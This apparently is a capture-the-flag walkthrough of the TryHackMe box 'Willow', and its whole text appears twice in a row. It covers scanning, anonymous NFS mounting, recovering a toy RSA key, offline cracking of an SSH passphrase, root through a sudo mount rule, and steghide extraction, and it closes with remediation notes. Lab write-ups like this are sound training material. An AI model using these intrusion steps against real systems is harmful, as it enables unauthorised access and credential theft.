# Willow — TryHackMe (Easy/Medium)

**Techniques:** Hex/decimal encoding layers, NFS anonymous mount, small
custom RSA key recovery, NOPASSWD sudo rule abuse via loop device mounting,
steganography on the final flag

## Overview

A folk song themed box built around a puzzle more than a classic exploit
chain. The web page hides an encoded message behind two layers of
hex/decimal encoding. That message points to an NFS share, which turns out
to be world-readable and holds a tiny, deliberately weak RSA key pair. Once
the private key is reconstructed, it decrypts to a full SSH private key,
which logs in as `willow`. From there a narrow sudo rule on `mount` leads to
root.

## Recon

```bash
nmap -sC -sV -Pn 10.112.189.231
```

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 6.7p1 Debian
80/tcp   open  http    Apache httpd 2.4.10 (Debian) — "Recovery Page"
111/tcp  open  rpcbind
2049/tcp open  nfs
```

NFS being exposed here turns out to matter a lot, not just noise.

```bash
gobuster dir -u http://10.112.189.231/ -w /usr/share/wordlists/dirb/common.txt
```

Nothing beyond the default page and the usual 403s on `.htaccess`. The
actual lead is inside the page source, not in hidden directories.

## Decoding the Hint

Viewing the page source shows a long string of encoded data buried in it.

![Hex dump in the page source](images/hex-dump-source.png)

Running it through CyberChef's "From Hex" recipe twice (hex to decimal, then
decimal to text) decodes it into a readable message:

![Decoding with CyberChef](images/cyberchef-decode.png)

```
Hey Willow, here's your SSH Private key -- you know where the decryption key is!
```

The phrase "you know where the decryption key is" is the actual clue: given
that NFS is open, that's the next place to look.

## Finding the Key via NFS

```bash
showmount -e 10.112.189.231
```

```
Export list for 10.112.189.231:
/var/failsafe *
```

![Checking NFS exports](images/nfs-showmount.png)

The share is exported to anyone (`*`), no restriction by host. Mounting it
locally:

```bash
mkdir /tmp/Willow
sudo mount -t nfs 10.112.189.231:/var/failsafe /tmp/Willow
ls -la /tmp/Willow
```

```
-rw-r--r--@ 62 root 30 Jan 2020  rsa_keys
```

![Mounting the share](images/nfs-mount.png)

```bash
cat rsa_keys
```

```
Public Key Pair: (23, 37627)
Private Key Pair: (61527, 37627)
```

![Contents of rsa_keys](images/rsa-keys-file.png)

This is a textbook-RSA key pair with a tiny modulus (37627), clearly meant
to be solved rather than used for real encryption. The public exponent is
23, the private exponent 61527, and the modulus is small enough to treat as
a puzzle rather than something needing to be factored from scratch.

## Decrypting the SSH Private Key

Feeding the ciphertext, the modulus, and the recovered decryption exponent
into a basic RSA encrypt/decrypt tool recovers the plaintext:

![Decrypting the ciphertext with modulus and private exponent](images/rsa-decrypt-tool.png)

The decrypted numeric values convert back to ASCII and reconstruct a full
PEM-formatted SSH private key:

```
-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: AES-128-CBC,...
...
```

Note the key is itself passphrase-protected (`ENCRYPTED` / `DEK-Info`), so
this isn't quite the end of it — but the passphrase is a much smaller
problem than reconstructing the key from scratch. Cracking it offline
(`ssh2john` + a wordlist) recovers the passphrase and unlocks the key.

```bash
ssh -i rsa willow@10.112.189.231 -o PubkeyAcceptedKeyTypes=+ssh-rsa
```

This lands a shell as `willow`.

## User Flag

```bash
ls -la
# user.jpg sitting in the home directory
scp -i rsa -o PubkeyAcceptedKeyTypes=+ssh-rsa willow@10.112.189.231:/home/willow/user.jpg .
```

The flag is hidden inside the image itself via steganography, extracted with
the same passphrase that unlocked the SSH key:

![User flag](images/user-flag.png)

```
THM{[REDACTED]}
```

## Privilege Escalation: Sudo Mount Abuse

```bash
sudo -l
```

```
User willow may run the following commands on willow-tree:
    (ALL : ALL) NOPASSWD: /bin/mount /dev/*
```

Being able to mount any `/dev/*` device as root, with no restriction on
filesystem or mount point, is effectively full control over what shows up on
the filesystem. Mounting the right device here exposes a hidden folder under
`willow`'s own home directory:

```bash
cd /home/willow/hidden
cat creds.txt
```

```
root:[REDACTED]
willow:[REDACTED]
```

## Root Flag

```bash
su root
cat /root/root.txt
```

```
This would be too easy, don't you think? I actually gave you the root flag
some time ago. You've got my password now -- go find your flag!
```

The real root flag is hidden in `user.jpg` as well, pulled out with steghide
using the same passphrase:

```bash
steghide --extract -sf user.jpg
```

```
THM{[REDACTED]}
```

## Root Cause & Remediation

- **Anonymous, world-exported NFS share.** `/var/failsafe` was exported to
  `*` with no host restriction, handing out the key material to anyone on
  the network. Fix: restrict NFS exports to specific hosts, and never store
  key material on a network share in the first place.
- **Toy RSA parameters used for anything resembling a real key.** A modulus
  that small is solvable in seconds; it only worked here because it was a
  deliberate puzzle, but the same mistake in production (small/reused RSA
  parameters) breaks real cryptography too. Fix: use properly generated keys
  of standard, modern sizes, never roll your own small-modulus RSA.
- **Weak SSH key passphrase.** Still crackable with a common wordlist even
  after everything else. Fix: long, random passphrases on private keys.
- **Overly broad sudo rule on mount.** `/bin/mount /dev/*` with no
  restriction on filesystem or options is equivalent to full root file
  access. Fix: scope sudo mount rules tightly to specific devices and mount
  options, or avoid delegating mount entirely.
- **Plaintext credentials on disk.** `creds.txt` stored both passwords in
  the clear. Fix: credentials belong in a vault, not a text file.# Willow — TryHackMe (Easy/Medium)

**Techniques:** Hex/decimal encoding layers, NFS anonymous mount, small
custom RSA key recovery, NOPASSWD sudo rule abuse via loop device mounting,
steganography on the final flag

## Overview

A folk song themed box built around a puzzle more than a classic exploit
chain. The web page hides an encoded message behind two layers of
hex/decimal encoding. That message points to an NFS share, which turns out
to be world-readable and holds a tiny, deliberately weak RSA key pair. Once
the private key is reconstructed, it decrypts to a full SSH private key,
which logs in as `willow`. From there a narrow sudo rule on `mount` leads to
root.

## Recon

```bash
nmap -sC -sV -Pn 10.112.189.231
```

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 6.7p1 Debian
80/tcp   open  http    Apache httpd 2.4.10 (Debian) — "Recovery Page"
111/tcp  open  rpcbind
2049/tcp open  nfs
```

NFS being exposed here turns out to matter a lot, not just noise.

```bash
gobuster dir -u http://10.112.189.231/ -w /usr/share/wordlists/dirb/common.txt
```

Nothing beyond the default page and the usual 403s on `.htaccess`. The
actual lead is inside the page source, not in hidden directories.

## Decoding the Hint

Viewing the page source shows a long string of encoded data buried in it.

![Hex dump in the page source](images/hex-dump-source.png)

Running it through CyberChef's "From Hex" recipe twice (hex to decimal, then
decimal to text) decodes it into a readable message:

![Decoding with CyberChef](images/cyberchef-decode.png)

```
Hey Willow, here's your SSH Private key -- you know where the decryption key is!
```

The phrase "you know where the decryption key is" is the actual clue: given
that NFS is open, that's the next place to look.

## Finding the Key via NFS

```bash
showmount -e 10.112.189.231
```

```
Export list for 10.112.189.231:
/var/failsafe *
```

![Checking NFS exports](images/nfs-showmount.png)

The share is exported to anyone (`*`), no restriction by host. Mounting it
locally:

```bash
mkdir /tmp/Willow
sudo mount -t nfs 10.112.189.231:/var/failsafe /tmp/Willow
ls -la /tmp/Willow
```

```
-rw-r--r--@ 62 root 30 Jan 2020  rsa_keys
```

![Mounting the share](images/nfs-mount.png)

```bash
cat rsa_keys
```

```
Public Key Pair: (23, 37627)
Private Key Pair: (61527, 37627)
```

![Contents of rsa_keys](images/rsa-keys-file.png)

This is a textbook-RSA key pair with a tiny modulus (37627), clearly meant
to be solved rather than used for real encryption. The public exponent is
23, the private exponent 61527, and the modulus is small enough to treat as
a puzzle rather than something needing to be factored from scratch.

## Decrypting the SSH Private Key

Feeding the ciphertext, the modulus, and the recovered decryption exponent
into a basic RSA encrypt/decrypt tool recovers the plaintext:

![Decrypting the ciphertext with modulus and private exponent](images/rsa-decrypt-tool.png)

The decrypted numeric values convert back to ASCII and reconstruct a full
PEM-formatted SSH private key:

```
-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: AES-128-CBC,...
...
```

Note the key is itself passphrase-protected (`ENCRYPTED` / `DEK-Info`), so
this isn't quite the end of it — but the passphrase is a much smaller
problem than reconstructing the key from scratch. Cracking it offline
(`ssh2john` + a wordlist) recovers the passphrase and unlocks the key.

```bash
ssh -i rsa willow@10.112.189.231 -o PubkeyAcceptedKeyTypes=+ssh-rsa
```

This lands a shell as `willow`.

## User Flag

```bash
ls -la
# user.jpg sitting in the home directory
scp -i rsa -o PubkeyAcceptedKeyTypes=+ssh-rsa willow@10.112.189.231:/home/willow/user.jpg .
```

The flag is hidden inside the image itself via steganography, extracted with
the same passphrase that unlocked the SSH key:

![User flag](images/user-flag.png)

```
THM{[REDACTED]}
```

## Privilege Escalation: Sudo Mount Abuse

```bash
sudo -l
```

```
User willow may run the following commands on willow-tree:
    (ALL : ALL) NOPASSWD: /bin/mount /dev/*
```

Being able to mount any `/dev/*` device as root, with no restriction on
filesystem or mount point, is effectively full control over what shows up on
the filesystem. Mounting the right device here exposes a hidden folder under
`willow`'s own home directory:

```bash
cd /home/willow/hidden
cat creds.txt
```

```
root:[REDACTED]
willow:[REDACTED]
```

## Root Flag

```bash
su root
cat /root/root.txt
```

```
This would be too easy, don't you think? I actually gave you the root flag
some time ago. You've got my password now -- go find your flag!
```

The real root flag is hidden in `user.jpg` as well, pulled out with steghide
using the same passphrase:

```bash
steghide --extract -sf user.jpg
```

```
THM{[REDACTED]}
```

## Root Cause & Remediation

- **Anonymous, world-exported NFS share.** `/var/failsafe` was exported to
  `*` with no host restriction, handing out the key material to anyone on
  the network. Fix: restrict NFS exports to specific hosts, and never store
  key material on a network share in the first place.
- **Toy RSA parameters used for anything resembling a real key.** A modulus
  that small is solvable in seconds; it only worked here because it was a
  deliberate puzzle, but the same mistake in production (small/reused RSA
  parameters) breaks real cryptography too. Fix: use properly generated keys
  of standard, modern sizes, never roll your own small-modulus RSA.
- **Weak SSH key passphrase.** Still crackable with a common wordlist even
  after everything else. Fix: long, random passphrases on private keys.
- **Overly broad sudo rule on mount.** `/bin/mount /dev/*` with no
  restriction on filesystem or options is equivalent to full root file
  access. Fix: scope sudo mount rules tightly to specific devices and mount
  options, or avoid delegating mount entirely.
- **Plaintext credentials on disk.** `creds.txt` stored both passwords in
  the clear. Fix: credentials belong in a vault, not a text file.
